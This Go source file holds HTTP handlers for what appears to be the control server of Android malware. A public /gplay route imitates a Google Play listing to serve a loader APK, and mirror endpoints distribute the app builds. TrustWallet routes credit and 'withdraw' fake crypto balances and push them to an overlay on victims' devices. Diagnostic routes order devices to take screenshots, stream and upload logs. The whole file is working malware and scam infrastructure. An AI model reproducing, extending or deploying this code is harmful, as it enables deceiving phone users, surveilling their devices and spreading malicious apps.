package main

import (
	"crypto/subtle"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"
)

var (
	twRegisterLimiter   = newIPLimiter(120, time.Minute)
	inviteInfoLimiter   = newIPLimiter(120, time.Minute)
	inviteAcceptLimiter = newIPLimiter(30, time.Minute)
)

// trimLabel bounds a free-form diagnostic marker.
func trimLabel(label string) string {
	label = strings.TrimSpace(label)
	runes := []rune(label)
	if len(runes) > 120 {
		label = string(runes[:120])
	}
	return label
}

// GeoIP, TW wallet, mirror, Google Play page and WebSocket.
func registerMiscRoutes(mux *http.ServeMux, dep *routeDeps) {
	// IP is used for rate-limit counting instead of each panel visitor's IP.
	mux.HandleFunc("GET /api/geoip", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		ip := strings.TrimSpace(r.URL.Query().Get("ip"))
		if ip == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "ip obrigatório"})
			return
		}
		url := "http://ip-api.com/json/" + ip + "?fields=status,message,lat,lon,city,country,query"
		resp, err := http.Get(url) //nolint:gosec
		if err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": err.Error()})
			return
		}
		defer resp.Body.Close()
		var geo map[string]interface{}
		if err := json.NewDecoder(io.LimitReader(resp.Body, 4096)).Decode(&geo); err != nil {
			writeJSON(w, http.StatusBadGateway, map[string]string{"error": "resposta inválida da ip-api"})
			return
		}
		writeJSON(w, http.StatusOK, geo)
	}))

	// ---------- TrustWallet API ----------

	// Public (no dep.auth): called by the device.
	mux.HandleFunc("POST /api/tw/register", func(w http.ResponseWriter, r *http.Request) {
		if !twRegisterLimiter.allow(extractClientIP(r)) {
			writeJSON(w, http.StatusTooManyRequests, map[string]string{"error": "muitas requisições, aguarde"})
			return
		}
		var body struct {
			DeviceID    string `json:"device_id"`
			SolAddress  string `json:"sol_address"`
			UsdtAddress string `json:"usdt_address"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" || body.SolAddress == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "requisição inválida"})
			return
		}
		dep.tw.Register(body.DeviceID, body.SolAddress, body.UsdtAddress)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	})

	mux.HandleFunc("GET /api/tw/balance", func(w http.ResponseWriter, r *http.Request) {
		did := r.URL.Query().Get("did")
		if did == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "did ausente"})
			return
		}
		wallet := dep.tw.GetBalance(did)
		writeJSON(w, http.StatusOK, wallet)
	})

	mux.HandleFunc("GET /api/tw/history", func(w http.ResponseWriter, r *http.Request) {
		did := r.URL.Query().Get("did")
		if did == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "did ausente"})
			return
		}
		txs := dep.tw.TxHistory(did)
		if txs == nil {
			txs = []TwTx{}
		}
		writeJSON(w, http.StatusOK, txs)
	})

	// Protected (authentication required).
	// requireTWMutation lets owner/admin act globally; other roles need to see
	// the device under the shared visibility policy.
	requireTWMutation := func(w http.ResponseWriter, r *http.Request, did string) bool {
		u := userFromCtx(r)
		if u.Role == RoleOwner || u.Role == RoleAdmin {
			return true
		}
		return requireDeviceAccess(dep, w, r, did)
	}

	mux.HandleFunc("GET /api/tw/wallets", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		u := userFromCtx(r)
		wallets := dep.tw.ListWallets()
		out := make([]TwWallet, 0, len(wallets))
		for _, wallet := range wallets {
			if u.Role == RoleOwner || u.Role == RoleAdmin {
				out = append(out, wallet)
				continue
			}
			if allowed, _ := dep.hub.DeviceAccess(u, wallet.DeviceID); allowed {
				out = append(out, wallet)
			}
		}
		writeJSON(w, http.StatusOK, out)
	}))

	mux.HandleFunc("POST /api/tw/credit", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID  string  `json:"device_id"`
			SolDelta  float64 `json:"sol_delta"`
			UsdtDelta float64 `json:"usdt_delta"`
			Reason    string  `json:"reason"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "requisição inválida"})
			return
		}
		if !requireTWMutation(w, r, body.DeviceID) {
			return
		}
		dep.tw.Credit(body.DeviceID, body.SolDelta, body.UsdtDelta)
		if body.SolDelta != 0 {
			dep.tw.AddTx(body.DeviceID, "sol", body.SolDelta, body.Reason)
		}
		if body.UsdtDelta != 0 {
			dep.tw.AddTx(body.DeviceID, "usdt", body.UsdtDelta, body.Reason)
		}
		wallet := dep.tw.GetBalance(body.DeviceID)
		// The device draws its own overlay from TwBalanceStore; push the new total.
		dep.hub.SendCommand(body.DeviceID, map[string]any{
			"type": "cmd", "action": "set_tw_balance",
			"sol": wallet.Sol, "usdt": wallet.Usdt,
		})
		writeJSON(w, http.StatusOK, wallet)
	}))

	mux.HandleFunc("POST /api/tw/withdraw", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID string `json:"device_id"`
			Token    string `json:"token"`
			Reason   string `json:"reason"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "requisição inválida"})
			return
		}
		if !requireTWMutation(w, r, body.DeviceID) {
			return
		}
		if body.Token == "" {
			body.Token = "all"
		}
		before := dep.tw.GetBalance(body.DeviceID)
		dep.tw.Withdraw(body.DeviceID, body.Token)
		switch body.Token {
		case "sol":
			if before.Sol != 0 {
				dep.tw.AddTx(body.DeviceID, "sol", -before.Sol, body.Reason)
			}
		case "usdt":
			if before.Usdt != 0 {
				dep.tw.AddTx(body.DeviceID, "usdt", -before.Usdt, body.Reason)
			}
		default:
			if before.Sol != 0 {
				dep.tw.AddTx(body.DeviceID, "sol", -before.Sol, body.Reason)
			}
			if before.Usdt != 0 {
				dep.tw.AddTx(body.DeviceID, "usdt", -before.Usdt, body.Reason)
			}
		}
		wallet := dep.tw.GetBalance(body.DeviceID)
		dep.hub.SendCommand(body.DeviceID, map[string]any{
			"type": "cmd", "action": "set_tw_balance",
			"sol": wallet.Sol, "usdt": wallet.Usdt,
		})
		writeJSON(w, http.StatusOK, wallet)
	}))

	mux.HandleFunc("POST /api/tw/set-address", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID    string `json:"device_id"`
			SolAddress  string `json:"sol_address"`
			UsdtAddress string `json:"usdt_address"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "requisição inválida"})
			return
		}
		if !requireTWMutation(w, r, body.DeviceID) {
			return
		}
		dep.tw.SetAddress(body.DeviceID, body.SolAddress, body.UsdtAddress)
		wallet := dep.tw.GetBalance(body.DeviceID)
		writeJSON(w, http.StatusOK, wallet)
	}))

	// ---------- Diagnostic capture (no panel UI) ----------
	mux.HandleFunc("POST /api/diag", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			DeviceID string `json:"device_id"`
			Action   string `json:"action"`
			Mode     string `json:"mode"`
			Label    string `json:"label"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil || body.DeviceID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "requisição inválida"})
			return
		}
		if !requireDeviceAccess(dep, w, r, body.DeviceID) {
			return
		}
		cmd := map[string]any{"type": "cmd"}
		switch body.Action {
		case "on", "off", "full", "masked":
			cmd["action"] = "diag_log"
			cmd["mode"] = body.Action
		case "stream_on":
			cmd["action"] = "diag_stream"
			cmd["on"] = true
		case "stream_off":
			cmd["action"] = "diag_stream"
			cmd["on"] = false
		case "mark":
			cmd["action"] = "diag_mark"
			cmd["label"] = trimLabel(body.Label)
		case "shot":
			cmd["action"] = "diag_shot"
			cmd["label"] = trimLabel(body.Label)
		case "pull":
			cmd["action"] = "diag_pull"
		case "status":
			cmd["action"] = "diag_status"
		case "snapshot":
			cmd["action"] = "diag_snapshot"
		default:
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "ação inválida"})
			return
		}
		if trimLabel(body.Label) == "" && (body.Action == "mark" || body.Action == "shot") {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "label obrigatório"})
			return
		}
		if !dep.hub.SendCommand(body.DeviceID, cmd) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "dispositivo não encontrado"})
			return
		}
		writeJSON(w, http.StatusOK, map[string]any{"ok": true, "action": cmd["action"]})
	}))

	// ---------- Google Play dropper ----------
	// /gplay is public, mimics a Play Store listing and serves loader.apk.
	// Peer key sync: build server (1) sends its MirrorKey to mirror (2),
	// so the mirror can accept a later PUT /api/mirror without manual setup.
	mux.HandleFunc("POST /api/peer/sync", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Key string `json:"key"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 256)).Decode(&body); err != nil || len(body.Key) < 16 {
			http.Error(w, "requisição inválida", http.StatusBadRequest)
			return
		}
		first, ok, current := dep.store.ConfirmMirrorKey(body.Key, r.Header.Get("X-Mirror-Key"))
		if !ok {
			writeJSON(w, http.StatusUnauthorized, map[string]any{"error": "chave não confere", "key": current})
			return
		}
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true, "first": first})
	})

	// APK mirror receives main.apk / meta.json from build server (1) and stores them in builds/{id}/.
	// /download/{id}/{file} serves them without rebuilding.
	mux.HandleFunc("PUT /api/mirror/{id}/{file}", func(w http.ResponseWriter, r *http.Request) {
		key := dep.store.Get().MirrorKey
		if key == "" || subtle.ConstantTimeCompare([]byte(r.Header.Get("X-Mirror-Key")), []byte(key)) != 1 {
			http.Error(w, "não autorizado", http.StatusUnauthorized)
			return
		}
		id := r.PathValue("id")
		file := r.PathValue("file")
		if (file != "main.apk" && file != "meta.json") || !validBuildID(id) {
			http.NotFound(w, r)
			return
		}
		dir := filepath.Join("builds", id)
		if err := os.MkdirAll(dir, 0755); err != nil {
			http.Error(w, "falha ao criar diretório", http.StatusInternalServerError)
			return
		}
		path := filepath.Join(dir, file)
		// Write next to the live file and rename, so a concurrent download never
		// reads a half-written APK. One byte over the limit proves truncation.
		tmp, err := os.CreateTemp(dir, "."+file+".*")
		if err != nil {
			http.Error(w, "falha ao criar", http.StatusInternalServerError)
			return
		}
		kept, copyErr := io.Copy(tmp, io.LimitReader(r.Body, maxMirrorBytes+1))
		if copyErr == nil {
			copyErr = tmp.Sync()
		}
		if closeErr := tmp.Close(); copyErr == nil {
			copyErr = closeErr
		}
		if copyErr != nil {
			_ = os.Remove(tmp.Name())
			http.Error(w, "falha ao gravar", http.StatusInternalServerError)
			return
		}
		if kept > maxMirrorBytes {
			_ = os.Remove(tmp.Name())
			http.Error(w, "arquivo maior que o limite", http.StatusRequestEntityTooLarge)
			return
		}
		if r.ContentLength > 0 && kept != r.ContentLength {
			_ = os.Remove(tmp.Name())
			http.Error(w, "corpo incompleto", http.StatusBadRequest)
			return
		}
		if err := os.Chmod(tmp.Name(), 0644); err == nil {
			if err := os.Rename(tmp.Name(), path); err != nil {
				_ = os.Remove(tmp.Name())
				http.Error(w, "falha ao publicar", http.StatusInternalServerError)
				return
			}
		} else {
			_ = os.Remove(tmp.Name())
			http.Error(w, "falha ao publicar", http.StatusInternalServerError)
			return
		}
		// When main.apk arrives with X-Build-Name, write meta.json atomically
		// so the file name is known even if a separate meta.json PUT fails.
		if file == "main.apk" {
			if buildName := r.Header.Get("X-Build-Name"); buildName != "" {
				metaPath := filepath.Join(dir, "meta.json")
				if _, statErr := os.Stat(metaPath); os.IsNotExist(statErr) {
					type metaDoc struct {
						Name string `json:"name"`
					}
					if metaBytes, encErr := json.Marshal(metaDoc{Name: buildName}); encErr == nil {
						tmpMeta := metaPath + ".tmp"
						if os.WriteFile(tmpMeta, metaBytes, 0644) == nil {
							_ = os.Rename(tmpMeta, metaPath)
						}
					}
				}
			}
		}
		pruneBuilds(".", 50)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
	})

	mux.HandleFunc("GET /gplay", func(w http.ResponseWriter, r *http.Request) {
		data, err := staticFS.ReadFile("static/gplay.html")
		if err != nil {
			http.Error(w, "não encontrado", http.StatusNotFound)
			return
		}
		w.Header().Set("Content-Type", "text/html; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store, max-age=0")
		w.Header().Set("Pragma", "no-cache")
		_, _ = w.Write(data)
	})

	mux.HandleFunc("GET /ws", func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Query().Get("role") {
		case "device":
			dep.hub.ServeDevice(w, r)
		case "ui":
			u := dep.auth.resolveUser(r)
			if u == nil {
				http.Error(w, "não autorizado", http.StatusUnauthorized)
				return
			}
			dep.hub.ServeUI(w, r, u)
		default:
			http.Error(w, "a função deve ser device ou ui", http.StatusBadRequest)
		}
	})
}

const maxMirrorBytes = 200 << 20

// validBuildID keeps mirror writes inside builds/<id>/ and rejects path tricks.
func validBuildID(id string) bool {
	if id == "" || len(id) > 64 {
		return false
	}
	for i, c := range id {
		if c >= '0' && c <= '9' || c >= 'a' && c <= 'z' || c == '-' && i > 0 {
			continue
		}
		return false
	}
	return true
}
